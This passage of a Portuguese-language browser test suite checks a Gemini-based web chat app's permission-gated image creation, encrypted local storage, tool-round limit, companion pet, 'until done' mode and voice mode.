  // v0.91.0: a memória do veredito vai cifrada junto da conversa (nada dela em claro no IndexedDB)
  const idDaAba = await js(nav, `sessionStorage.getItem(${JSON.stringify(CHAVE_DA_ABA_WEB)})`);
  const registro = await lerLoja(nav, 'dados', `conversa:${idDaAba}`);
  assert.equal(registro.cifrado, 2);
  assert.equal(registro.claro.includes('Comece com um cardápio curto'), false, 'as mudanças só cifradas');
  // recarregar a página: o botão volta embaixo do mesmo veredito, e a nota de antes continua valendo
  assert.deepEqual(await js(nav, 'window.__erros'), []);
  await recarregar(nav);
  await esperar(nav, `Boolean(document.querySelector(${JSON.stringify(DE_NOVO)}))`, 20000);
  assert.equal(await js(nav, 'document.querySelectorAll(".conselho-de-novo").length'), 1);
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-agente")].at(-1).contains(document.querySelector(".conselho-de-novo"))'), true);
  await js(nav, `document.querySelector(${JSON.stringify(DE_NOVO)}).click()`);
  await esperar(nav, 'document.getElementById("dlg-conselho").open');
  assert.equal(await texto(nav, 'dlg-conselho-titulo'), 'Avaliar de novo com as mudanças');
  assert.ok((await js(nav, 'document.getElementById("conselho-ideia").value')).startsWith(ideiaNova), 'a ideia do último conselho');
  assert.equal(await js(nav, 'document.getElementById("conselho-objetivo").value'), 'pessoal', 'o pedido do último conselho');
  assert.deepEqual(await js(nav, '[...document.querySelectorAll("#conselho-perguntas label")].map((l) => l.textContent)'), ['Onde você cozinharia?', 'Quanto custa cada marmita?']);
  await js(nav, "document.getElementById('conselho-resposta-1').value = 'R$ 25'");
  await js(nav, `sessionStorage.setItem('__conselho', ${comNota(9)})`);
  await chamar();
  assert.match((await respostas(nav)).at(-1), /Antes das mudanças: 7 de 10 \(🧪 Teste antes de investir\) → agora: 9 de 10 \(\+2\)/, 'a nota de antes veio da memória guardada');

  // o diálogo de sempre volta ao normal (o título, sem perguntas, a ideia da caixa ou a última)
  await clicar(nav, 'btn-conselho');
  await esperar(nav, 'document.getElementById("dlg-conselho").open');
  assert.equal(await texto(nav, 'dlg-conselho-titulo'), 'Conselho: a ideia é boa de verdade?');
  assert.equal(await visivel(nav, 'conselho-perguntas'), false);
  assert.equal(await js(nav, 'document.querySelector(\'#dlg-conselho button[value="chamar"]\').textContent'), 'Chamar o conselho');
  await js(nav, 'document.querySelector(\'#dlg-conselho button[value=""]\').click()');
  await esperar(nav, '!document.getElementById("dlg-conselho").open');
  // uma conversa nova: o botão some com o veredito
  await clicar(nav, 'btn-nova');
  await esperar(nav, '!document.querySelector(".conselho-de-novo")');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

// v0.96.0: criar imagem no chat da versão web. A IA chama criar_imagem; antes de qualquer pedido de imagem, a página
// pergunta (o cartão de permissão do chat) com o modelo, o tamanho e o preço; o Nano Banana 3 faz a foto (aqui, um PNG de
// verdade, com um rascunho do pensamento antes, que não é o resultado); ela aparece com o Baixar, fica cifrada neste
// navegador e volta ao recarregar; a IA recebe o resultado com o id da chamada (sem os bytes); "Não permitir" não pede
// nada; "sempre" vale até aquele preço; sem cota no Nano Banana 3, o reserva do mesmo tamanho e preço faz, e o aviso vem
// depois; sem espaço para guardar, ela aparece da memória da página e o aviso pede para baixar; apagar a conversa apaga as
// imagens dela (as guardadas e a cópia da memória); numa resposta, no máximo 4 rodadas de ferramenta
test('Gemini Code Web no navegador: criar imagem no chat — o Nano Banana 3 pergunta antes (modelo, tamanho e preço), a imagem aparece e volta ao recarregar (cifrada), "Não permitir" não cria, "sempre" vale até o preço, a reserva só avisa depois de fazer, sem espaço ela aparece e pede para baixar, apagar a conversa apaga as imagens (também a da memória) e no máximo 4 rodadas de ferramenta', { skip: pular, timeout: 300000 }, async (t) => {
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await js(nav, 'if (document.getElementById("melhorar").checked) document.getElementById("melhorar").click()'); // um pedido a menos por fala
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.readyState === "complete" && !document.querySelector(".msg-chave")');

  const ASSINATURA = 'YXNzaW5hdHVyYS1kby1wZW5zYW1lbnRv';
  const chamada = (id, args) => ({ partes: [{ functionCall: { name: 'criar_imagem', args, id }, thoughtSignature: ASSINATURA }] });
  const deImagem = async (desde) => (await pedidos(nav)).slice(desde).filter((p) => p.url.includes(':generateContent') && /banana|-image/.test(p.url));
  const filaDeImagens = (...itens) => js(nav, `sessionStorage.setItem('__imagens', JSON.stringify(${JSON.stringify(itens)}))`);
  const mandar = (t) => js(nav, `document.getElementById('texto').value = ${JSON.stringify(t)}; document.getElementById('form').requestSubmit()`);
  const CARTAO_ABERTO = 'Boolean(document.querySelector(".msg-pergunta .cartao-botoes"))';
  const textoDoCartao = () => js(nav, '[...document.querySelectorAll(".msg-pergunta .cartao-texto")].at(-1).textContent');
  const tocar = (rotulo) => js(nav, `[...document.querySelectorAll(".msg-pergunta .cartao-botoes button")].find((b) => b.textContent === ${JSON.stringify(rotulo)}).click()`);
  const IMAGENS_PRONTAS = (n) => `(() => { const i = [...document.querySelectorAll(".msg-agente figure.midia-imagem img")]; return i.length === ${n} && i.every((x) => x.complete && x.naturalWidth > 0); })()`;
  const naTela = () => js(nav, '[...document.querySelectorAll(".msg-agente figure.midia-imagem")].map((f) => ({ nome: f.querySelector(".midia-nome").textContent, largura: f.querySelector("img").naturalWidth, baixar: f.querySelector("a.midia-baixar") ? f.querySelector("a.midia-baixar").getAttribute("download") : null }))');
  const chavesDosDados = () => js(nav, 'new Promise((ok) => { const r = indexedDB.open("gemini-code-web", 1); r.onsuccess = () => { const q = r.result.transaction("dados", "readonly").objectStore("dados").getAllKeys(); q.onsuccess = () => ok(q.result.map(String).sort()); }; })');
  const imagensGuardadas = async () => (await chavesDosDados()).filter((k) => k.startsWith('imagem:'));

  // 1) a IA chama criar_imagem: o cartão diz o modelo (o Nano Banana 3, o padrão), o tamanho e o preço, e nenhum pedido
  // de imagem sai antes de a pessoa permitir
  let antes = (await pedidos(nav)).length;
  const DESCRICAO = 'um gato astronauta flutuando perto da Lua, em aquarela, com "Miau" escrito no capacete';
  await fila(nav, { sse: ['Vou criar a imagem.', chamada('c1', { descricao: DESCRICAO, formato: 'quadrado' })] }, { sse: ['Pronto: o gato astronauta ', 'ficou lindo!'] });
  await mandar('cria uma imagem de um gato astronauta');
  await esperar(nav, CARTAO_ABERTO, 30000);
  const pergunta = await textoDoCartao();
  assert.ok(pergunta.startsWith(`Criar uma imagem com IA: "${DESCRICAO}"\nNano Banana 3, 2K, 1:1 — cerca de US$ 0,05 no plano pago.\n`), pergunta);
  assert.match(pergunta, /criar imagem só funciona no plano pago/);
  assert.equal((await deImagem(antes)).length, 0, 'nenhuma imagem pedida antes de a pessoa permitir');
  let ps = await streams(nav, antes);
  assert.equal(ps.length, 1);
  assert.deepEqual(ps[0].corpo.tools.flatMap((x) => x.functionDeclarations.map((f) => f.name)), ['criar_imagem'], 'a única ferramenta do chat');
  assert.match(ps[0].corpo.systemInstruction.parts[0].text, /criar_imagem/);
  assert.equal((await respostas(nav)).at(-1), 'Vou criar a imagem.', 'o que a IA escreveu antes fica acima do cartão');
  await tocar('Permitir');
  await esperar(nav, PRONTO, 60000);

  // a foto: um pedido só, ao Nano Banana 3, com a chave no cabeçalho (nunca na URL), 2K e 1:1, só com a descrição
  const im = await deImagem(antes);
  assert.equal(im.length, 1);
  assert.equal(im[0].url, 'https://generativelanguage.googleapis.com/v1beta/models/gemini-nano-banana-3:generateContent');
  assert.equal(im[0].chave, CHAVE);
  assert.deepEqual(im[0].corpo, { contents: [{ role: 'user', parts: [{ text: DESCRICAO }] }], generationConfig: { responseModalities: ['TEXT', 'IMAGE'], imageConfig: { aspectRatio: '1:1', imageSize: '2K' } } });
  // a IA recebe a chamada como veio (com a assinatura do pensamento) e o resultado com o id dela, sem a imagem
  ps = await streams(nav, antes);
  assert.equal(ps.length, 2);
  const [doModelo, resultado] = ps[1].corpo.contents.slice(-2);
  assert.deepEqual(doModelo, { role: 'model', parts: [{ text: 'Vou criar a imagem.' }, { functionCall: { name: 'criar_imagem', args: { descricao: DESCRICAO, formato: 'quadrado' }, id: 'c1' }, thoughtSignature: ASSINATURA }] });
  assert.equal(resultado.role, 'user');
  assert.equal(resultado.parts.length, 1);
  assert.deepEqual(Object.keys(resultado.parts[0]), ['functionResponse'], 'o cartão da imagem (o campo midia) não vai para o Google');
  assert.deepEqual(resultado.parts[0].functionResponse, { name: 'criar_imagem', response: { resultado: 'Imagem criada e mostrada na conversa (Nano Banana 3, 2K, 1:1).' }, id: 'c1' });
  // na tela: a imagem final (48 px; o rascunho do pensamento tem 16), com o Baixar, e a resposta depois dela
  await esperar(nav, IMAGENS_PRONTAS(1), 20000);
  const [primeira] = await naTela();
  assert.match(primeira.nome, /^imagem-\d{8}-\d{6}\.png$/);
  assert.deepEqual(primeira, { nome: primeira.nome, largura: 48, baixar: primeira.nome });
  assert.equal((await respostas(nav)).at(-1), 'Pronto: o gato astronauta ficou lindo!');
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-pergunta .cartao-estado")].at(-1).textContent'), 'Você permitiu.');
  // guardada só cifrada: os bytes (cifrado 3) e o índice (cifrado 2)
  let guardadas = await imagensGuardadas();
  assert.equal(guardadas.length, 1);
  const bytes = await lerLoja(nav, 'dados', guardadas[0]);
  assert.equal(bytes.cifrado, 3);
  assert.equal(bytes.claro.includes('IHDR'), false, 'nada do PNG em claro');
  assert.equal((await lerLoja(nav, 'dados', 'imagens')).cifrado, 2);

  // 2) recarregando, a imagem volta (do armazenamento cifrado), no mesmo lugar da conversa
  await recarregar(nav);
  await esperar(nav, IMAGENS_PRONTAS(1), 20000);
  assert.deepEqual(await naTela(), [primeira]);
  assert.match((await respostas(nav)).at(-1), /Pronto: o gato astronauta ficou lindo!$/);

  // 3) "Não permitir": nenhum pedido de imagem; a IA fica sabendo (com o id da chamada) e responde
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: [chamada('c2', { descricao: 'um cachorro surfista numa onda gigante', formato: 'stories', tamanho: '4K' })] }, { sse: ['Tudo bem, não criei.'] });
  await mandar('agora um cachorro surfista em 4K para os stories');
  await esperar(nav, CARTAO_ABERTO, 30000);
  assert.match(await textoDoCartao(), /\nNano Banana 3, 4K, 9:16 — cerca de US\$ 0,11 no plano pago\.\n/);
  await tocar('Não permitir');
  await esperar(nav, PRONTO, 60000);
  assert.equal((await deImagem(antes)).length, 0, 'não permitido: nenhuma imagem pedida (nem cobrada)');
  ps = await streams(nav, antes);
  assert.equal(ps.length, 2);
  assert.equal(ps[1].corpo.contents.at(-1).parts[0].functionResponse.id, 'c2');
  assert.match(ps[1].corpo.contents.at(-1).parts[0].functionResponse.response.erro, /A pessoa não permitiu criar a imagem/);
  assert.equal((await respostas(nav)).at(-1), 'Tudo bem, não criei.');
  assert.equal((await naTela()).length, 1);

  // 4) "sempre" (pela "Outra resposta"), e o Nano Banana 3 sem a cota do dia: o Nano Banana 2.1 (o mesmo tamanho, a mesma
  // proporção e o mesmo preço) faz, e o aviso vem só depois da foto
  antes = (await pedidos(nav)).length;
  await filaDeImagens({ status: 429, corpo: { error: { code: 429, status: 'RESOURCE_EXHAUSTED', message: 'Quota exceeded for metric: generate_content_paid_tier_requests, limit: 250, model: gemini-nano-banana-3', details: [{ '@type': 'type.googleapis.com/google.rpc.QuotaFailure', violations: [{ quotaId: 'GenerateRequestsPerDayPerProjectPerModel', quotaValue: '250' }] }] } } });
  await fila(nav, { sse: [chamada('c3', { descricao: 'um farol ao pôr do sol', formato: 'quadrado' })] }, { sse: ['Fiz o farol.'] });
  await mandar('e um farol ao pôr do sol');
  await esperar(nav, CARTAO_ABERTO, 30000);
  await js(nav, '(() => { const f = [...document.querySelectorAll(".msg-pergunta .cartao-outra")].at(-1); f.querySelector("input").value = "sempre"; f.requestSubmit(); })()');
  await esperar(nav, PRONTO, 60000);
  assert.deepEqual((await deImagem(antes)).map((p) => [p.url.match(/models\/([^:]+):/)[1], p.corpo.generationConfig.imageConfig]), [
    ['gemini-nano-banana-3', { aspectRatio: '1:1', imageSize: '2K' }],
    ['gemini-nano-banana-2.1', { aspectRatio: '1:1', imageSize: '2K' }],
  ]);
  assert.equal((await alertas(nav)).at(-1), 'O Nano Banana 3 não pôde agora (a cota do dia acabou): usei o Nano Banana 2.1, no mesmo tamanho e sem custar mais.');
  await esperar(nav, IMAGENS_PRONTAS(2), 20000);
  ps = await streams(nav, antes);
  assert.match(ps[1].corpo.contents.at(-1).parts[0].functionResponse.response.resultado, /^Imagem criada e mostrada na conversa \(Nano Banana 2\.1, 2K, 1:1\)\. Aviso: O Nano Banana 3 não pôde agora/);
  assert.equal((await respostas(nav)).at(-1), 'Fiz o farol.');

  // 5) depois do "sempre", uma imagem até aquele preço não pergunta de novo (uma 1K custa menos); a resposta vazia depois
  // da ferramenta vira o que aconteceu
  const cartoes = await js(nav, 'document.querySelectorAll(".msg-pergunta").length');
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Mais uma, menor.', chamada('c4', { descricao: 'um ícone de foguete', formato: 'quadrado', tamanho: '1K' })] }, { sse: [] });
  await mandar('e um ícone de foguete pequeno');
  await esperar(nav, PRONTO, 60000);
  assert.equal(await js(nav, 'document.querySelectorAll(".msg-pergunta").length'), cartoes, 'até o preço do "sempre", não pergunta');
  assert.deepEqual((await deImagem(antes)).map((p) => p.corpo.generationConfig.imageConfig), [{ aspectRatio: '1:1', imageSize: '1K' }]);
  await esperar(nav, IMAGENS_PRONTAS(3), 20000);
  assert.equal((await respostas(nav)).at(-1), 'Mais uma, menor.\n\nPronto: a imagem está aí em cima.');
  guardadas = await imagensGuardadas();
  assert.equal(guardadas.length, 3);

  // 5b) o navegador não deixou guardar (sem espaço): a imagem aparece assim mesmo (da memória da página), o aviso pede para
  // baixar agora, e a IA fica sabendo
  await js(nav, 'window.__guardarBinario = GeminiWebBase.dados.guardarBinario; GeminiWebBase.dados.guardarBinario = () => Promise.reject(new DOMException("cheio", "QuotaExceededError"))');
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: [chamada('c5', { descricao: 'uma xícara de café fumegante', formato: 'quadrado' })] }, { sse: ['Fiz o café.'] });
  await mandar('e uma xícara de café');
  await esperar(nav, PRONTO, 60000);
  await js(nav, 'GeminiWebBase.dados.guardarBinario = window.__guardarBinario');
  assert.equal((await deImagem(antes)).length, 1);
  assert.equal((await alertas(nav)).at(-1), 'A imagem não ficou guardada neste navegador (sem espaço, ou o app trancou): baixe agora pelo botão Baixar.');
  await esperar(nav, IMAGENS_PRONTAS(4), 20000);
  ps = await streams(nav, antes);
  assert.match(ps[1].corpo.contents.at(-1).parts[0].functionResponse.response.resultado, /Ela não ficou guardada neste navegador: a pessoa precisa baixar agora\.$/);
  assert.equal((await respostas(nav)).at(-1), 'Fiz o café.');
  assert.equal((await imagensGuardadas()).length, 3, 'nada novo guardado');

  // 6) o menu da conversa (na lista do lado): exportar leva as imagens pelo nome; apagar (o navegador confirma) apaga as
  // imagens dela, e cancelar não apaga nada
  await esperar(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length === 1');
  const menu = async (acao) => {
    await js(nav, 'document.querySelector("#lista-conversas .item-conversa .menu-conversa").click()');
    await esperar(nav, 'document.getElementById("dlg-conversa").open');
    await js(nav, `document.querySelector('#dlg-conversa button[value="${acao}"]').click()`);
    await esperar(nav, '!document.getElementById("dlg-conversa").open');
  };
  await js(nav, 'window.__md = null; const criarUrl = URL.createObjectURL; URL.createObjectURL = (b) => { if (b && /markdown/.test(b.type)) b.text().then((t) => { window.__md = t; }); return criarUrl.call(URL, b); }');
  await menu('exportar');
  await esperar(nav, 'typeof window.__md === "string"');
  const md = await js(nav, 'window.__md');
  assert.equal((md.match(/^\(imagem: imagem-\d{8}-\d{6}\.png\)$/gm) || []).length, 4, md);
  assert.ok(md.includes(`(imagem: ${primeira.nome})`));
  assert.doesNotMatch(md, /iVBORw0KGgo|functionCall|thoughtSignature/, 'nem os bytes, nem as chamadas');
  await js(nav, 'window.confirm = () => false');
  await menu('apagar');
  await new Promise((r) => setTimeout(r, 300));
  assert.equal(await js(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length'), 1, 'cancelado: a conversa fica');
  assert.equal((await imagensGuardadas()).length, 3, 'cancelado: as imagens ficam');
  // até apagar a conversa, as imagens dela servem pela /api/midia; depois, nenhuma (nem a cópia da memória da página,
  // também a da imagem que não ficou guardada)
  const ids = await js(nav, 'GeminiWebApi.pedir("/api/historico", {}).then((r) => r.json()).then((h) => h.mensagens.flatMap((m) => (m.midias || []).map((x) => x.id)))');
  assert.equal(ids.length, 4);
  const idsGuardados = (await imagensGuardadas()).map((k) => k.slice('imagem:'.length));
  assert.equal(idsGuardados.length, 3);
  assert.ok(idsGuardados.every((id) => ids.includes(id)));
  assert.equal(ids.filter((id) => !idsGuardados.includes(id)).length, 1, 'uma só na memória da página');
  const statusDa = (id) => js(nav, `GeminiWebApi.pedir("/api/midia", { id: ${JSON.stringify(id)} }).then((r) => r.status)`);
  for (const id of ids) assert.equal(await statusDa(id), 200, id);
  await js(nav, 'window.confirm = () => true');
  await menu('apagar');
  await esperar(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length === 0');
  await esperar(nav, '!document.querySelector(".msg-agente figure.midia-imagem")');
  const fim = Date.now() + 10000;
  while ((await imagensGuardadas()).length && Date.now() < fim) await new Promise((r) => setTimeout(r, 100));
  assert.deepEqual(await imagensGuardadas(), [], 'as imagens da conversa apagada saem do armazenamento');
  for (const id of ids) assert.equal(await statusDa(id), 404, `${id} depois de apagar a conversa`);

  // 7) numa resposta, no máximo 4 rodadas de ferramenta: o quinto pedido vai sem ela (as chamadas e os resultados
  // anteriores viram texto), e uma chamada que venha mesmo assim não roda. Até o preço do "sempre", sem cartão
  antes = (await pedidos(nav)).length;
  await fila(nav, ...[1, 2, 3, 4, 5].map((n) => ({ sse: [chamada(`r${n}`, { descricao: `uma estrela número ${n}`, formato: 'quadrado' })] })));
  await mandar('cria estrelas sem parar');
  await esperar(nav, PRONTO, 90000);
  assert.equal((await deImagem(antes)).length, 4, 'quatro imagens, nunca a quinta');
  ps = await streams(nav, antes);
  assert.equal(ps.length, 5);
  assert.ok(ps.slice(0, 4).every((p) => Array.isArray(p.corpo.tools)), 'os quatro primeiros com a ferramenta');
  assert.equal(ps[4].corpo.tools, undefined, 'o quinto sem ferramenta');
  const partes = ps[4].corpo.contents.flatMap((c) => c.parts);
  assert.ok(partes.every((x) => Object.keys(x).join() === 'text'), 'sem ferramenta, nenhuma chamada nem resultado vai como tal');
  assert.ok(partes.some((x) => x.text === '[usei a ferramenta criar_imagem: "uma estrela número 4"]'));
  assert.ok(partes.some((x) => x.text === '[resultado de criar_imagem: Imagem criada e mostrada na conversa (Nano Banana 3, 2K, 1:1).]'));
  await esperar(nav, IMAGENS_PRONTAS(4), 20000);
  assert.equal((await respostas(nav)).at(-1), 'Pronto: as imagens estão aí em cima.');
  assert.equal(await js(nav, 'document.querySelectorAll(".msg-pergunta").length'), 0, 'até o preço do "sempre", sem cartão');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no navegador (v0.99.0): o bichinho conversa com o nome que a pessoa deu (a instrução vai junto, sem ferramentas), guarda o assunto e a conversa continua no chat', { skip: pular, timeout: 180000 }, async (t) => {
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await js(nav, 'if (document.getElementById("melhorar").checked) document.getElementById("melhorar").click()'); // um pedido a menos
  await ir(nav, `${base}/bichinho`);
  await esperar(nav, 'Boolean(window.__bichinho)');
  assert.equal(await texto(nav, 'subtitulo'), 'Mestre Supremo · Tuim · nível 1');
  await fila(nav, { sse: ['Golaço! ', 'Eu vi tudo.'] });
  await js(nav, `document.getElementById('texto').value = 'Viu o gol do time ontem?'; document.getElementById('form').requestSubmit()`);
  await esperar(nav, '!window.__bichinho.est.ocupado && document.querySelectorAll("#falas .fala.ia").length === 1');
  assert.equal(await texto(nav, 'balao'), 'Golaço! Eu vi tudo.');
  const p = (await streams(nav)).at(-1).corpo;
  const sistema = p.systemInstruction.parts[0].text;
  assert.ok(sistema.includes(Seg.REGRAS), 'as regras de conduta continuam');
  assert.match(sistema, /Nesta conversa você é o bichinho companheiro da pessoa: um Tuim \(um passarinho de tela, verde, nível 1\) que se chama "Mestre Supremo"/);
  assert.match(sistema, /O assunto da conversa: esporte\./);
  assert.equal(p.tools, undefined, 'o bichinho não declara ferramentas (nem o criar_imagem do chat)');
  assert.equal(p.contents.at(-1).parts[0].text, 'Viu o gol do time ontem?', 'o texto da pessoa vai como veio');
  const guardado = JSON.parse(await js(nav, 'localStorage.getItem("gemini-code-bichinho")'));
  assert.deepEqual([guardado.tema, guardado.conversas, guardado.xp], ['esporte', 1, 3]);
  // um contexto inventado é recusado antes do Gemini (o mesmo núcleo do celular)
  const antes = (await pedidos(nav)).length;
  const ruim = await js(nav, 'GeminiWebApi.pedir("/api/conversa", { texto: "oi", bichinho: { nomeDaIA: "x", humor: "furioso" } }).then(async (r) => ({ status: r.status, corpo: await r.json() }))');
  assert.equal(ruim.status, 400);
  assert.match(ruim.corpo.erro, /^bichinho inválido/);
  assert.equal((await pedidos(nav)).length, antes);
  // a mesma conversa do chat (a página do bichinho mostra só as últimas; o chat, tudo)
  await ir(nav, `${base}/`);
  await esperar(nav, '[...document.querySelectorAll(".msg-agente .conteudo")].some((c) => c.innerText.includes("Golaço"))');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no navegador (v0.99.0): o modo até terminar — a IA segue sozinha até marcar que terminou (as marcas não aparecem), para quando repete, e a conversa guardada junta as partes', { skip: pular, timeout: 180000 }, async (t) => {
  const AT = require('../src/site/publico/ate-terminar-nucleo');
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await js(nav, 'if (document.getElementById("melhorar").checked) document.getElementById("melhorar").click()'); // um pedido a menos
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.readyState === "complete" && !document.querySelector(".msg-chave")');
  const ligado = () => js(nav, 'document.getElementById("btn-ate").getAttribute("aria-pressed")');
  assert.equal(await ligado(), 'false', 'começa desligado (como no celular)');
  await clicar(nav, 'btn-ate');
  assert.equal(await ligado(), 'true');

  // 1) a primeira parte sem a marca volta com a fala de continuar; a segunda marca que terminou (a marca chega partida
  // em dois pedaços e não aparece)
  let antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Comecei: ', 'fiz a parte 1.'] }, { sse: ['Fiz a parte 2. ', 'Conferi tudo.\n\n[TAREFA CONC', 'LUÍDA]'] });
  await enviar(nav, 'faz a tarefa em duas partes');
  let ps = await streams(nav, antes);
  assert.equal(ps.length, 2);
  for (const p of ps) assert.ok(p.corpo.systemInstruction.parts[0].text.endsWith(AT.INSTRUCAO), 'a instrução do modo vai no fim do prompt do sistema');
  assert.deepEqual(ps[1].corpo.contents.slice(-3), [
    { role: 'user', parts: [{ text: 'faz a tarefa em duas partes' }] },
    { role: 'model', parts: [{ text: 'Comecei: fiz a parte 1.' }] },
    { role: 'user', parts: [{ text: AT.CONTINUAR }] },
  ]);
  assert.equal((await respostas(nav)).at(-1), 'Comecei: fiz a parte 1.\n\nFiz a parte 2. Conferi tudo.');
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-agente .selo")].map((s) => s.textContent).at(-1)'), '✓ Tarefa concluída');
  assert.equal(await js(nav, 'document.body.innerText.includes("[TAREFA") || document.body.innerText.includes("[modo até terminar]")'), false, 'nem a marca nem a fala de continuar aparecem');

  // 2) a mesma resposta duas vezes seguidas: para, com o selo
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Ainda estou vendo.'] }, { sse: ['Ainda estou vendo.'] });
  await enviar(nav, 'e agora a outra tarefa');
  assert.equal((await streams(nav, antes)).length, 2);
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-agente .selo")].map((s) => s.textContent).at(-1)'), 'Parou: o agente repetiu a resposta');

  // 3) recarregando: o modo continua ligado nesta aba, e a conversa junta as partes de cada resposta (sem a fala de
  // continuar e sem as marcas)
  await recarregar(nav);
  await esperar(nav, 'document.querySelectorAll(".msg-agente .conteudo").length === 2');
  assert.equal(await ligado(), 'true', 'a aba lembra do modo');
  assert.deepEqual(await respostas(nav), ['Comecei: fiz a parte 1.\n\nFiz a parte 2. Conferi tudo.', 'Ainda estou vendo.\n\nAinda estou vendo.']);
  assert.equal(await js(nav, 'document.body.innerText.includes("[TAREFA") || document.body.innerText.includes("[modo até terminar]")'), false);

  // 4) desligado: um pedido só, sem a instrução, e uma marca que a IA escreva mesmo assim também não aparece
  await clicar(nav, 'btn-ate');
  assert.equal(await ligado(), 'false');
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Feito. [TAREFA CONCLUÍDA]'] });
  await enviar(nav, 'só uma coisa');
  ps = await streams(nav, antes);
  assert.equal(ps.length, 1);
  assert.ok(!ps[0].corpo.systemInstruction.parts[0].text.includes('MODO ATÉ TERMINAR'));
  assert.equal((await respostas(nav)).at(-1), 'Feito.');
  assert.equal(await js(nav, 'document.querySelectorAll(".msg-agente .selo").length'), 0, 'fora do modo, sem selo');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no navegador (v0.99.0): o modo voz (/voz) — a esfera conversa e a voz do navegador fala a resposta, o até terminar, a pergunta antes da imagem, o holograma, e o Chat é a mesma conversa', { skip: pular, timeout: 240000 }, async (t) => {
  const AT = require('../src/site/publico/ate-terminar-nucleo');
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await js(nav, 'if (document.getElementById("melhorar").checked) document.getElementById("melhorar").click()'); // um pedido a menos
  // do chat, o botão "Modo voz" abre o /voz
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.readyState === "complete" && !document.querySelector(".msg-chave")');
  await js(nav, 'window.__paginaAntiga = true; document.getElementById("btn-modo-voz").click()');
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete" && location.pathname === "/voz"');
  assert.equal(await js(nav, 'document.title'), 'Gemini Code — modo voz');
  assert.ok(await js(nav, 'Boolean(document.getElementById("orbe"))'), 'a esfera');
  assert.equal(await js(nav, 'document.getElementById("btn-chat").getAttribute("href")'), '/chat');
  const estado = () => texto(nav, 'estado');
  const mandar = (t) => js(nav, `document.getElementById('texto').value = ${JSON.stringify(t)}; document.getElementById('form').requestSubmit()`);
  const falou = (t) => esperar(nav, `window.__falas.join(' ').includes(${JSON.stringify(t)})`, 30000);

  // 1) escrever (ou falar) e ouvir a resposta: a voz do próprio navegador
  let antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Oi! ', 'Tudo certo por aqui.'] });
  await mandar('oi, tudo bem?');
  await falou('Tudo certo por aqui.');
  assert.equal(await js(nav, 'document.getElementById("resposta").innerText.trim()'), 'Oi! Tudo certo por aqui.');
  let ps = await streams(nav, antes);
  assert.equal(ps.length, 1);
  assert.ok(ps[0].corpo.systemInstruction.parts[0].text.includes(Seg.REGRAS), 'as regras de conduta vão junto');
  assert.equal(ps[0].corpo.contents.at(-1).parts[0].text, 'oi, tudo bem?');

  // 2) o modo até terminar pela esfera: continua sozinho e fala o fim
  await clicar(nav, 'btn-ate');
  assert.equal(await js(nav, 'document.getElementById("btn-ate").getAttribute("aria-pressed")'), 'true');
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Parte um.'] }, { sse: ['Parte dois. ', '[TAREFA CONCLUÍDA]'] });
  await mandar('faz em duas partes');
  await falou('Parte dois.');
  ps = await streams(nav, antes);
  assert.equal(ps.length, 2);
  assert.ok(ps[0].corpo.systemInstruction.parts[0].text.endsWith(AT.INSTRUCAO));
  assert.equal(ps[1].corpo.contents.at(-1).parts[0].text, AT.CONTINUAR);
  assert.equal(await js(nav, 'document.querySelector("#resposta .selo").textContent'), '✓ Tarefa concluída');
  assert.equal(await js(nav, 'window.__falas.some((f) => f.includes("[TAREFA"))'), false, 'a marca não é falada');
  await clicar(nav, 'btn-ate');

  // 3) criar uma imagem pela voz: a pergunta antes (o modelo, o tamanho e o preço), e a imagem no painel
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: [{ partes: [{ functionCall: { name: 'criar_imagem', args: { descricao: 'um farol na tempestade' }, id: 'v1' } }] }] }, { sse: ['Pronto: ', 'o farol está aí.'] });
  await mandar('cria uma imagem de um farol na tempestade');
  await esperar(nav, '!document.getElementById("pergunta").hidden', 30000);
  assert.ok((await texto(nav, 'pergunta-texto')).startsWith('Criar uma imagem com IA: "um farol na tempestade"\nNano Banana 3, 2K'));
  assert.equal((await pedidos(nav)).slice(antes).filter((p) => /banana/.test(p.url)).length, 0, 'nenhuma imagem antes de a pessoa permitir');
  await clicar(nav, 'btn-sim');
  await falou('o farol está aí.');
  await esperar(nav, '(() => { const i = document.querySelector("#midias figure.midia-imagem img"); return Boolean(i) && i.complete && i.naturalWidth > 0; })()', 20000);
  assert.equal((await pedidos(nav)).slice(antes).filter((p) => /banana/.test(p.url)).length, 1);

  // 4) o holograma: a esfera em quatro vistas (e volta)
  await clicar(nav, 'btn-holo');
